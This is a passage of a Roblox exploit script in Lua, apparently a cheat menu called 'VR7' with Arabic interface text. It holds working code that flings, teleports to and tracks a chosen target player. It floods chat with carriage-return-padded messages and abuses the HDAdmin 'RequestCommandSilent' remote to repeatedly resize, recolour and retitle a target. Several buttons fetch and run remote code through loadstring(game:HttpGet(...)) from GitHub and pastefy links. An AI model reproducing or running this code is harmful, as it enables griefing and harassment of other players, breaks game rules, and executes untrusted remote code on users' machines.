                                    Game.Players.LocalPlayer.Character.Humanoid:ChangeState(Enum.HumanoidStateType.GettingUp)
                                    Game.Players.LocalPlayer.Character.Animate.Enabled = true
                                end
                            end)
                            local LandmineIterator, LandmineIndex, MineIterator = ipairs(Workspace.MinefieldV2.Landmines.Mines:GetChildren())
                            while true do
                                local CurrentMine
                                MineIterator, CurrentMine = LandmineIterator(LandmineIndex, MineIterator)
                                if MineIterator == nil then
                                    break
                                end
                                wait()
                                pcall(function()
                                    if CurrentMine:IsA("Model") then
                                        Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = CurrentMine.WorldPivot
                                    end
                                end)
                            end
                        end
                    end
                end)
                LoadChatAlert()
            end
        else
            SendNotify("\239\191\189\217\132\216\167\216\173\216\184\216\169", "\239\191\189\216\176\216\167 \216\167\217\132\217\133\216\167\216\168 \217\133\216\175\216\185\217\136\217\133 \217\133\217\134 \216\167\217\132\216\179\217\131\216\177\216\168\216\170 \216\170\217\136\216\172\216\175 \217\133\217\138\216\178\216\167\216\170 \216\174\216\167\216\181\217\135 \216\168\217\132\217\133\216\167\216\168", 10)
            getgenv().RainbowGui = CreateButtonWithText(TargetSectionFrame, "Spam_Skins", "\239\191\189\216\185\216\183\216\167\216\161 \216\167\217\132\217\130\217\134\216\168\217\132\216\169", UDim2.new(0, 210, 0, 400), "\239\191\189\216\167\216\168 \216\167\217\132\217\130\217\134\216\168\217\132\216\169", 0)
            getgenv().ToggleButton = CreateButtonWithText(GameSectionFrame, "Spam_Skins", "\239\191\189\216\182\216\167\216\175 \216\167\217\132\216\183\217\138\216\173\216\169", UDim2.new(0, 25, 0, 225), "\239\191\189\216\167\216\168 \216\167\217\132\217\130\217\134\216\168\217\132\216\169", 0)
            getgenv().ToggleButton = CreateButtonWithText(TargetSectionFrame, "Spam_Skins", "\239\191\189\217\132\216\170\216\177\217\131\217\138\216\178 \216\185\217\132\217\138\217\135", UDim2.new(0, 25, 0, 450), "\239\191\189\216\167\216\168 \216\167\217\132\217\130\217\134\216\168\217\132\216\169", 0)
            getgenv().SpamSkinsButton = CreateButtonWithText(GameSectionFrame, "Spam_Skins", "\239\191\189\216\182\216\167\216\175 \216\167\217\132\216\170\216\178\216\173\217\132\217\130", UDim2.new(0, 210, 0, 225), "\239\191\189\216\167\216\168 \216\167\217\132\217\130\217\134\216\168\217\132\216\169", 0)
            TargetSectionFrame.CanvasSize = UDim2.new(0, 0, 1.5, 0)
            getgenv().RainbowGui.ToggleButton.MouseButton1Click:Connect(function()
                if TargetPlayerName ~= nil then
                    ChangeToggleColor(getgenv().RainbowGui.ToggleButton)
                    if getgenv().RainbowGui.ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) then
                        SendNotify("System VR7", "\239\191\189\217\132\216\182\216\173\217\138\216\169 \217\138\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 \217\133\216\185\217\131 \216\168\217\132\217\130\217\138\217\133 \n \216\174\217\132\217\131 \217\130\216\177\217\138\216\168 \217\133\217\134 \216\167\217\132\216\182\216\173\217\138\216\169 \216\173\216\170\216\167 \217\138\216\182\216\168\216\183 \216\167\217\131\216\171\216\177", 5)
                        while getgenv().RainbowGui.ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) do
                            task.wait()
                            pcall(function()
                                local PlayerBomb = GetBomb(Game.Players.LocalPlayer)
                                if PlayerBomb then
                                    local TimeLeftTextLabel = PlayerBomb:FindFirstChild("TimeLeft", true)
                                    if tonumber(TimeLeftTextLabel.Text) <= 2 then
                                        wait(0.3)
                                        local SavedHumanoidRootPartCFrame = Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame
                                        repeat
                                            task.wait()
                                            pcall(function()
                                                Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = CFrame.new(PlayersService[TargetPlayerName].Character.Torso.Position)
                                            end)
                                        until not GetBomb(Game.Players.LocalPlayer)
                                        Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = SavedHumanoidRootPartCFrame
                                    end
                                end
                            end)
                        end
                    end
                end
            end)
            getgenv().ToggleButton.ToggleButton.MouseButton1Click:Connect(function()
                if TargetPlayerName ~= nil then
                    ChangeToggleColor(getgenv().ToggleButton.ToggleButton)
                    if getgenv().TeleportButton.ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) then
                        SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\216\183\217\129\216\167\216\161 \217\133\216\182\216\167\216\175 \216\167\217\132\217\130\217\134\216\167\216\168\217\132 \216\167\217\136\217\132\216\167", 3)
                        getgenv().ToggleButton.ToggleButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                        return
                    end
                    if getgenv().ToggleButton.ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) then
                        while getgenv().ToggleButton.ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) do
                            task.wait()
                            pcall(function()
                                Game.Players.LocalPlayer.Character:SetPrimaryPartCFrame(CFrame.new(Game.Players.LocalPlayer.Character.PrimaryPart.Position, Vector3.new(PlayersService[TargetPlayerName].Character.HumanoidRootPart.Position.X, Game.Players.LocalPlayer.Character.PrimaryPart.Position.Y, PlayersService[TargetPlayerName].Character.HumanoidRootPart.Position.Z)))
                            end)
                        end
                    end
                end
            end)
            getgenv().SpamSkinsButton.ToggleButton.MouseButton1Click:Connect(function()
                ChangeToggleColor(getgenv().SpamSkinsButton.ToggleButton)
                if getgenv().SpamSkinsButton.ToggleButton.Ticket_Asset.ImageColor3 ~= Color3.fromRGB(0, 255, 0) then
                    local IcePart = Workspace.Arenas.Arena5ICED.Map.Ice
                    local IcePhysicalProperties = IcePart.CustomPhysicalProperties or PhysicalProperties.New()
                    IcePart.CustomPhysicalProperties = PhysicalProperties.New(IcePhysicalProperties.Density, IcePhysicalProperties.Friction, IcePhysicalProperties.Elasticity, 100, IcePhysicalProperties.ElasticityWeight)
                else
                    SendNotify("VR7 System", "\239\191\189\216\167\216\176 \216\167\217\132\216\167\217\133\216\177 \217\138\217\136\217\130\217\129 \216\167\217\132\216\170\216\178\216\173\217\132\217\130 \216\185\217\132\217\137 \216\167\217\132\216\172\217\132\217\138\216\175")
                    local IcePart = Workspace.Arenas.Arena5ICED.Map.Ice
                    local IcePhysicalProperties = IcePart.CustomPhysicalProperties or PhysicalProperties.New()
                    IcePart.CustomPhysicalProperties = PhysicalProperties.New(IcePhysicalProperties.Density, IcePhysicalProperties.Friction, IcePhysicalProperties.Elasticity, 1, IcePhysicalProperties.ElasticityWeight)
                end
            end)
            getgenv().ToggleButton.ToggleButton.MouseButton1Click:Connect(function()
                ChangeToggleColor(getgenv().ToggleButton.ToggleButton)
                if getgenv().ToggleButton.ToggleButton.Ticket_Asset.ImageColor3 ~= Color3.fromRGB(0, 255, 0) then
                    pcall(function()
                        Game.Workspace:FindFirstChild("AntiFall-Part"):Destroy()
                    end)
                else
                    local AntiFallPart = Instance.new("Part", Workspace)
                    AntiFallPart.Name = "AntiFall-Part"
                    AntiFallPart.Color = Color3.fromRGB(218, 133, 65)
                    AntiFallPart.Size = Vector3.new(61, 1, 62)
                    AntiFallPart.Anchored = true
                    AntiFallPart.CanCollide = true
                    AntiFallPart.Position = Vector3.new(42.99999237060547, 0.55, - 30)
                    AntiFallPart.Material = Enum.Material.Wood
                end
            end)
            LoadChatAlert()
        end
    else
        SendNotify("\239\191\189\217\132\216\167\216\173\216\184\216\169", "\239\191\189\216\176\216\167 \216\167\217\132\217\133\216\167\216\168 \217\133\216\175\216\185\217\136\217\133 \217\133\217\134 \216\167\217\132\216\179\217\131\216\177\216\168\216\170 \216\170\217\136\216\172\216\175 \217\133\217\138\216\178\216\167\216\170 \216\174\216\167\216\181\217\135 \216\168\217\132\217\133\216\167\216\168", 10)
        getgenv().TeleportButton = CreateButtonWithText(GameSectionFrame, "VehicleFling_Button", "\239\191\189\217\132\217\134\217\130 \216\175\216\177\216\167\216\172\216\169", UDim2.new(0, 210, 0, 225), "\239\191\189\216\172\217\133\216\185 \216\167\217\132\216\185\216\177\216\168", 0)
        getgenv().ToggleButton = CreateButtonWithText(GameSectionFrame, "GetHats_Button", "\239\191\189\216\174\216\176 \216\167\217\132\217\130\216\168\216\185\216\167\216\170", UDim2.new(0, 25, 0, 275), "\239\191\189\216\172\217\133\216\185 \216\167\217\132\216\185\216\177\216\168", 0)
        getgenv().ToggleButton = CreateButtonWithText(GameSectionFrame, "Ball_Fling", "\239\191\189\217\132\217\134\217\130 \217\131\217\136\216\177\216\169", UDim2.new(0, 25, 0, 225), "\239\191\189\216\172\217\133\216\185 \216\167\217\132\216\185\216\177\216\168", 0)
        getgenv().TeleportButton.ToggleButton.MouseButton1Click:Connect(function()
            ChangeToggleColor(getgenv().TeleportButton.ToggleButton)
            if getgenv().TeleportButton.ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) then
                SendNotify("\239\191\189\217\132\216\167\216\173\216\184\216\169", "\239\191\189\216\167\216\176 \216\167\217\132\216\167\217\133\216\177 \217\138\216\183\217\138\216\177 \216\167\217\138 \216\180\216\174\216\181 \217\138\216\181\216\175\217\133 \216\168\216\175\216\177\216\167\216\172\216\170\217\131 \217\136\216\167\217\134\216\170 \216\170\216\179\217\136\217\130\217\135\216\167", 10)
                SendNotify("\239\191\189\216\173\216\176\217\138\216\177", "\239\191\189\216\167\216\170\216\177\217\131\216\168 \216\179\217\138\216\167\216\177\216\169 \217\136\216\167\217\134\216\170 \217\133\216\180\216\186\217\132 \217\135\216\176\216\167 \216\167\217\132\216\167\217\133\216\177", 10)
                local BounceVelocity = 0.1
                while getgenv().TeleportButton.ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) do
                    task.wait()
                    Game:GetService("RunService").Heartbeat:Wait()
                    local PlayerCharacter = Game.Players.LocalPlayer.Character
                    if PlayerCharacter then
                        PlayerCharacter = PlayerCharacter:FindFirstChild("HumanoidRootPart")
                    end
                    if PlayerCharacter then
                        local CurrentVelocity = PlayerCharacter.Velocity
                        PlayerCharacter.Velocity = CurrentVelocity * 1000 + Vector3.new(0, 1000, 0)
                        Game:GetService("RunService").RenderStepped:Wait()
                        PlayerCharacter.Velocity = CurrentVelocity
                        Game:GetService("RunService").Stepped:Wait()
                        PlayerCharacter.Velocity = CurrentVelocity + Vector3.new(0, BounceVelocity, 0)
                        BounceVelocity = - BounceVelocity
                    end
                    local PlayerIterator, PlayerList, PlayerIndex = ipairs(Game.Players:GetPlayers())
                    while true do
                        local CurrentPlayer
                        PlayerIndex, CurrentPlayer = PlayerIterator(PlayerList, PlayerIndex)
                        if PlayerIndex == nil then
                            break
                        end
                        if CurrentPlayer ~= Game.Players.LocalPlayer then
                            local ChildIterator, ChildInstance, ChildIndex = ipairs(CurrentPlayer:GetChildren())
                            while true do
                                local CurrentChild
                                ChildIndex, CurrentChild = ChildIterator(ChildInstance, ChildIndex)
                                if ChildIndex == nil then
                                    break
                                end
                                if CurrentChild:IsA("BasePart") then
                                    CurrentChild.CanCollide = false
                                end
                            end
                        end
                    end
                end
            end
        end)
        getgenv().ToggleButton.ToggleButton.MouseButton1Click:Connect(function()
            local OriginalCFrame = Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame
            local StoreChildIterator, StoreInstanceIterator, CurrentStoreInstance = ipairs(Workspace.Map["Store made by: xXA4MaDXx"].Skin:GetDescendants())
            while true do
                local ProximityPromptInstance
                CurrentStoreInstance, ProximityPromptInstance = StoreChildIterator(StoreInstanceIterator, CurrentStoreInstance)
                if CurrentStoreInstance == nil then
                    break
                end
                if ProximityPromptInstance:IsA("ProximityPrompt") then
                    Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = ProximityPromptInstance.Parent.PrimaryPart.CFrame
                    task.wait(0.1)
                    Fireproximityprompt(ProximityPromptInstance)
                end
            end
            Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = OriginalCFrame
        end)
        getgenv().ToggleButton.ToggleButton.MouseButton1Click:Connect(function()
            ChangeToggleColor(getgenv().ToggleButton.ToggleButton)
            if getgenv().ToggleButton.ToggleButton.Ticket_Asset.ImageColor3 ~= Color3.fromRGB(0, 255, 0) then
                getgenv().Loopfling = false
            else
                getgenv().Loopfling = true
                if not getgenv().Working then
                    if Workspace["Football plan"].Football:FindFirstChild("Ball") then
                        SendNotify("\239\191\189\217\132\216\167\216\173\216\184\216\169", "\239\191\189\216\176\216\167 \216\167\216\174\216\170\217\129\216\170 \216\167\217\132\217\131\217\136\216\177\216\169 \216\179\217\136\217\129 \216\170\216\172\216\175\217\135\216\167 \217\129\217\138 \216\167\217\132\217\133\217\132\216\185\216\168", 5)
                        Flinger(Workspace["Football plan"].Football.Ball)
                    else
                        SendNotify("\239\191\189\216\183\216\167", "\239\191\189\216\176\216\177\216\167 \217\132\216\167\217\138\217\136\216\172\216\175 \217\131\217\136\216\177\216\169 \217\129\217\138 \216\167\217\132\216\179\217\138\216\177\217\129\216\177 \217\138\216\177\216\172\217\137 \216\170\216\186\217\138\217\138\216\177 \216\167\217\132\216\179\217\138\216\177\217\129\216\177", 5)
                    end
                end
            end
        end)
        LoadChatAlert()
    end
    if GetRank() and GetRank() ~= "Not Enabled" then
        getgenv().AdminSpamming = CreateButtonWithText(TargetSectionFrame, "Spamming_Commands", "\239\191\189\216\179\216\174 \216\167\217\136\216\167\217\133\216\177", UDim2.new(0, 210, 0, 400), "\239\191\189\216\173\216\170\216\167\216\172 \216\167\216\175\217\133\217\134", 0)
        getgenv().AdminSpamming.ToggleButton.MouseButton1Click:Connect(function()
            if TargetPlayerName ~= nil then
                ChangeToggleColor(getgenv().getgenv().AdminSpamming.ToggleButton)
                if getgenv().AdminSpamming.ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) then
                    while getgenv().AdminSpamming.ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) do
                        pcall(function()
                            local CommandName = Game:GetService("Players").LocalPlayer.PlayerGui:WaitForChild("HDAdminInterface").MainFrame.Pages.Settings.Custom["AE1 Prefix"].SettingValue.TextBox.Text
                            local CommandName = PlayersService[TargetPlayerName].Character:FindFirstChild("HDAdminTitle", true)
                            Game:GetService("ReplicatedStorage"):WaitForChild("HDAdminHDClient"):WaitForChild("Signals"):WaitForChild("RequestCommandSilent"):InvokeServer(CommandName .. "size " .. PlayersService[TargetPlayerName].Name .. " 3")
                            Game:GetService("ReplicatedStorage"):WaitForChild("HDAdminHDClient"):WaitForChild("Signals"):WaitForChild("RequestCommandSilent"):InvokeServer(CommandName .. "unfly " .. PlayersService[TargetPlayerName].Name)
                            Game:GetService("ReplicatedStorage"):WaitForChild("HDAdminHDClient"):WaitForChild("Signals"):WaitForChild("RequestCommandSilent"):InvokeServer(CommandName .. "height " .. PlayersService[TargetPlayerName].Name .. " 0")
                            Game:GetService("ReplicatedStorage"):WaitForChild("HDAdminHDClient"):WaitForChild("Signals"):WaitForChild("RequestCommandSilent"):InvokeServer(CommandName .. "color " .. PlayersService[TargetPlayerName].Name .. " PK")
                            if CommandName and CommandName.TextLabel.Text ~= "\239\191\189\216\173\216\168\216\169" then
                                Game:GetService("ReplicatedStorage"):WaitForChild("HDAdminHDClient"):WaitForChild("Signals"):WaitForChild("RequestCommandSilent"):InvokeServer(CommandName .. "titlepk " .. PlayersService[TargetPlayerName].Name .. " \217\129\216\173\216\168\216\169")
                            elseif not CommandName then
                                Game:GetService("ReplicatedStorage"):WaitForChild("HDAdminHDClient"):WaitForChild("Signals"):WaitForChild("RequestCommandSilent"):InvokeServer(CommandName .. "titlepk " .. PlayersService[TargetPlayerName].Name .. " \217\129\216\173\216\168\216\169")
                            end
                        end)
                        wait(5)
                    end
                end
            end
        end)
    end
    CreateToggle(SpamButton)
    CreateClicker(ChatMissingButton)
    CreateClicker(JerkingButton)
    CreateToggle(ToggleButton)
    CreateClicker(WalkSpeedButton)
    CreateClicker(ClearCheckpointButton)
    CreateClicker(JumpPowerButton)
    CreateClicker(SaveCheckpointButton)
    CreateClicker(RespawnButton)
    CreateClicker(TeleportToolButton)
    CreateClicker(FlySpeedButton)
    CreateToggle(NoclipButton)
    CreateToggle(ShiftLockButton)
    CreateToggle(InvisibleButton)
    CreateToggle(ViewTargetButton)
    CreateToggle(ViewTargetButton)
    CreateToggle(FlingTargetButton)
    CreateToggle(FocusTargetButton)
    CreateToggle(TargetButton)
    CreateToggle(HeadsitTargetButton)
    CreateToggle(StandTargetButton)
    CreateToggle(TargetButton)
    CreateToggle(BackpackTargetButton)
    CreateToggle(RepeatTalkButton)
    CreateClicker(TeleportTargetButton)
    CreateClicker(VampireAnimButton)
    CreateClicker(HeroAnimButton)
    CreateClicker(DefaultAnimButton)
    CreateClicker(ZombieClassicAnimButton)
    CreateClicker(MageAnimButton)
    CreateClicker(GhostAnimButton)
    CreateClicker(ElderAnimButton)
    CreateClicker(LevitationAnimButton)
    CreateClicker(AstronautAnimButton)
    CreateClicker(NinjaAnimButton)
    CreateClicker(WerewolfAnimButton)
    CreateClicker(CartoonAnimButton)
    CreateClicker(PirateAnimButton)
    CreateClicker(SneakyAnimButton)
    CreateClicker(ToyAnimButton)
    CreateClicker(KnightAnimButton)
    CreateClicker(StylizedAnimButton)
    CreateClicker(StylishAnimButton)
    CreateClicker(RobotAnimButton)
    CreateClicker(BubblyAnimButton)
    CreateClicker(ConfidentAnimButton)
    CreateClicker(PopstarButton)
    CreateClicker(PrincessButton)
    CreateClicker(CowboyAnimButton)
    CreateClicker(PatrolAnimButton)
    CreateClicker(AnimationButton)
    CreateClicker(getgenv().SaluteAnimationR15)
    CreateClicker(getgenv().ArmcutAnimationButtonR6)
    CreateClicker(getgenv().BoxesAnimationR6)
    CreateClicker(getgenv().FaintAnimationButton)
    CreateClicker(getgenv().DoggyAnimationButton)
    CreateClicker(getgenv().HugButton)
    CreateClicker(getgenv().DolphinAnimationButton)
    CreateClicker(getgenv().Sb3awyAnimationButton)
    CreateClicker(getgenv().ZombieWalkAnimationR15)
    CreateClicker(getgenv().FlingArmsButton)
    CreateClicker(getgenv().SleepyAnimationButton)
    CreateClicker(getgenv().CrazyAnimationR15)
    CreateClicker(getgenv().B3b3AnimationButtonR15)
    CreateClicker(getgenv().HugAnimationR6)
    CreateClicker(getgenv().BangAnimationButton)
    CreateClicker(getgenv().InsaneAnimationButton)
    CreateClicker(getgenv().BackpackHeadAnimationR6)
    CreateClicker(getgenv().FloatingHeadAnimationR6)
    CreateClicker(getgenv().JerkingAnimationButton)
    CreateClicker(getgenv().IllusionAnimationR6)
    CreateToggle(AntiFlingButton)
    CreateToggle(AntiChatSpyButton)
    CreateToggle(AntiAFKButton)
    CreateToggle(ShadersButton)
    CreateClicker(DayButton)
    CreateClicker(NightButton)
    CreateClicker(RejoinButton)
    CreateClicker(WhoWeAreButton)
    CreateClicker(FreeEmotesButton)
    CreateClicker(InfYieldButton)
    CreateClicker(ServerHopButton)
    CreateClicker(AdButton)
    task.wait(0.5)
    function ChangeSection(SectionButton)
        SectionClickedName = string.split(SectionButton.Name, "_")[1]
        local SectionsContainer = SectionList
        local IteratorFunction, ChildTable, CurrentChild = pairs(SectionsContainer:GetChildren())
        while true do
            local ChildInstance
            CurrentChild, ChildInstance = IteratorFunction(ChildTable, CurrentChild)
            if CurrentChild == nil then
                break
            end
            if ChildInstance.Name == SectionButton.Name then
                ChildInstance.Transparency = 0
            else
                ChildInstance.Transparency = 0.5
            end
        end
        local ChildrenContainer = BackgroundImageLabel
        local ChildIterator, ChildTable, CurrentChild = pairs(ChildrenContainer:GetChildren())
        while true do
            local SectionFrame
            CurrentChild, SectionFrame = ChildIterator(ChildTable, CurrentChild)
            if CurrentChild == nil then
                break
            end
            if SectionFrame:IsA("ScrollingFrame") then
                SectionForName = string.split(SectionFrame.Name, "_")[1]
                if string.find(SectionClickedName, SectionForName) then
                    SectionFrame.Visible = true
                else
                    SectionFrame.Visible = false
                end
            end
        end
    end
    local BannedUserIds = {
        "8233108521",
        "4542242689",
        "8145979278",
        "5350231752",
        "951402104",
        "2393639720",
        "7610949712",
        "1783292590",
        "8334377717",
        "7551627155",
        "2824436628",
        "5837426408",
        "7873156557",
        "697531197",
        "7552480459"
    }
    function UpdateTarget(TargetPlayer)
        pcall(function()
            if table.find(BannedUserIds, tostring(TargetPlayer.UserId)) or (table.find(Loadstring(Game:HttpGet("https://raw.githubusercontent.com/Hm5011/hussain/refs/heads/main/Hehehe"))(), tostring(TargetPlayer.UserId)) or table.find(Loadstring(Game:HttpGet("https://raw.githubusercontent.com/VR7ss/OMK/refs/heads/main/Usernames"))(), tostring(TargetPlayer.UserId))) then
                Game:GetService("StarterGui"):SetCore("SendNotification", {
                    Title = "VR7 Team",
                    Text = "\239\191\189\216\167\217\138\217\133\217\131\217\134\217\131 \216\167\216\174\216\170\217\138\216\167\216\177 \217\135\216\176\216\167 \216\167\217\132\216\167\216\185\216\168\n \217\132\216\167\217\134\217\135 \217\133\216\173\217\133\217\138 \217\133\217\134 \216\181\216\167\216\173\216\168 \216\167\217\132\216\179\217\131\216\177\216\168\216\170",
                    Duration = 5,
                    Icon = "rbxassetid://136772242182146"
                })
                local SoundEffect = Instance.new("Sound", Game.Workspace)
                SoundEffect.SoundId = "rbxassetid://1862047553"
                SoundEffect.Volume = 10
                SoundEffect.Ended:Connect(function()
                    SoundEffect:Destroy()
                end)
                local SoundInstance = SoundEffect
                SoundEffect.Play(SoundInstance)
                TargetPlayer = nil
            end
        end)
        if TargetPlayer == nil then
            TargetNameInput.Text = "@target..."
            UserIDTargetLabel.Text = "UserID: \nDisplay: \nJoined: "
            TargetImage.Image = "rbxassetid://10818605405"
            TargetPlayerName = nil
            if FlingTargetButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) then
                FlingTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                SpamButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            end
            ViewTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            ViewTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            FocusTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            TargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            HeadsitTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            StandTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            BackpackTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            TargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            RepeatTalkButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            if TalkRepeater then
                TalkRepeater:Disconnect()
            end
            if AutoResponder then
                AutoResponder:Disconnect()
            end
            pcall(function()
                getgenv().AdminSpamming.ToggleButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            end)
            pcall(function()
                if Game.PlaceId == 11379739543 then
                    getgenv().RainbowGui.ToggleButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                    getgenv().ToggleButton.ToggleButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                end
            end)
        else
            TargetPlayerName = TargetPlayer.Name
            TargetNameInput.Text = TargetPlayer.Name
            UserIDTargetLabel.Text = "UserID: " .. TargetPlayer.UserId .. "\nDisplay: " .. TargetPlayer.DisplayName .. "\nJoined: " .. Os.Date("%d-%m-%Y", Os.Time() - TargetPlayer.AccountAge * 24 * 3600) .. " [\216\179\217\134\216\169/\216\180\217\135\216\177/\217\138\217\136\217\133]"
            TargetImage.Image = PlayersService:GetUserThumbnailAsync(TargetPlayer.UserId, Enum.ThumbnailType.HeadShot, Enum.ThumbnailSize.HeadshotThumbnailSize)
            RepeatTalkButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            if TalkRepeater then
                TalkRepeater:Disconnect()
            end
            if AutoResponder then
                AutoResponder:Disconnect()
            end
            FocusTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
        end
    end
    ChangeSection(HomeSectionButton)
    HomeSectionButton.MouseButton1Click:Connect(function()
        ChangeSection(HomeSectionButton)
    end)
    GameSectionButton.MouseButton1Click:Connect(function()
        ChangeSection(GameSectionButton)
    end)
    CharacterSectionButton.MouseButton1Click:Connect(function()
        ChangeSection(CharacterSectionButton)
    end)
    TargetSectionButton.MouseButton1Click:Connect(function()
        ChangeSection(TargetSectionButton)
    end)
    AnimationsSectionButton.MouseButton1Click:Connect(function()
        ChangeSection(AnimationsSectionButton)
    end)
    MiscSectionButton.MouseButton1Click:Connect(function()
        ChangeSection(MiscSectionButton)
    end)
    CreditsSectionButton.MouseButton1Click:Connect(function()
        ChangeSection(CreditsSectionButton)
    end)
    SpamButton.MouseButton1Click:Connect(function()
        ChangeToggleColor(SpamButton)
        if SpamButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) then
            repeat
                wait(0.15)
                Send(NotificationText)
            until SpamButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(255, 0, 0)
        end
    end)
    ChatMissingButton.MouseButton1Click:Connect(function()
        if Game:GetService("TextChatService").ChatVersion ~= Enum.ChatVersion.TextChatService then
            SendNotify("System VR7", "\239\191\189\216\167\216\176 \216\167\217\132\217\134\217\136\216\185 \217\133\217\134 \216\167\217\132\216\180\216\167\216\170 \216\186\217\138\216\177 \217\133\216\175\216\185\217\136\217\133 \216\168\216\179\216\168\216\168 \217\136\216\172\217\136\216\175 \216\173\217\133\216\167\217\138\217\135", 5)
        else
            local RetryCounter = 0
            repeat
                task.wait()
                RetryCounter = RetryCounter + 1
                Send("\239\191\189\216\167\217\138\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r\r.")
            until RetryCounter >= 3
            SendNotify("System VR7", "\239\191\189\217\134\216\170\216\168\217\135 \216\167\216\176\216\167 \216\170\216\179\217\136\217\138 \216\179\216\168\216\167\217\133 \217\131\216\171\217\138\216\177 \216\167\216\173\216\170\217\133\216\167\217\132 \217\138\216\172\217\138\217\131 \216\170\216\173\216\176\217\138\216\177", 5)
        end
    end)
    JerkingButton.MouseButton1Click:Connect(function()
        local ScriptLoader = Loadstring(Game:HttpGet("https://raw.githubusercontent.com/Bwhw827g29wh/Scripts/refs/heads/main/FetchAndExecute.lua"))()
        local LocalPlayer = Game.Players.LocalPlayer
        local PlayerCharacter = LocalPlayer.Character or LocalPlayer.CharacterAdded:Wait()
        if PlayerCharacter then
            local Humanoid = PlayerCharacter:FindFirstChildOfClass("Humanoid")
            if Humanoid and Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
                ScriptLoader:FetchAndExecute("https://pastefy.app/YZoglOyJ/raw")
            else
                ScriptLoader:FetchAndExecute("https://pastefy.app/wa3v2Vgm/raw")
            end
        end
    end)
    CommandInput.FocusLost:Connect(function()
        Command = CommandInput.Text
        Execute(Command)
        CommandInput.Text = ""
    end)
    ChatBar.FocusLost:Connect(function()
        NotificationText = ChatBar.Text
    end)
    WalkSpeedButton.MouseButton1Click:Connect(function()
        if Game.PlaceId ~= 11379739543 then
            pcall(function()
                local FilteredText = WalkSpeedInput.Text:gsub("%D", "")
                local WalkSpeedValue = FilteredText == "" and 16 or FilteredText
                LocalPlayer.Character.Humanoid.WalkSpeed = tonumber(WalkSpeedValue)
                SendNotify("System VR7", "\239\191\189\217\133 \216\170\216\173\216\175\217\138\216\171 \216\167\217\132\216\179\216\177\216\185\216\169", 5)
            end)
        else
            if getgenv().Tpwalking then
                getgenv().Tpwalking = false
                SendNotify("System VR7", "\239\191\189\216\182\216\186\216\183 \217\133\216\177\216\169 \216\171\216\167\217\134\217\138\216\169 \217\132\217\132\216\170\216\179\216\177\217\138\216\185", 5)
            elseif not getgenv().Tpwalking then
                getgenv().Tpwalking = true
                SendNotify("System VR7", "\239\191\189\216\182\216\186\216\183 \217\133\216\177\216\169 \216\171\216\167\217\134\217\138\216\169 \217\132\216\167\216\177\216\172\216\167\216\185 \216\167\217\132\216\179\216\177\216\185\216\169 \216\167\217\132\216\183\216\168\217\138\216\185\217\138\216\169", 5)
            end
            local JumpPowerText = WalkSpeedInput.Text:gsub("%D", "")
            local JumpPowerValue = JumpPowerText == "" and 1 or (tonumber(JumpPowerText) > 10 and 10 or JumpPowerText)
            while getgenv().Tpwalking do
                task.wait()
                pcall(function()
                    local HeartbeatWaitResult = Game:GetService("RunService").Heartbeat:Wait()
                    if Game.Players.LocalPlayer.Character.Humanoid.MoveDirection.Magnitude <= 0 then
                        Game.Players.LocalPlayer.Character:TranslateBy(Game.Players.LocalPlayer.Character.Humanoid.MoveDirection * HeartbeatWaitResult * 10)
                    else
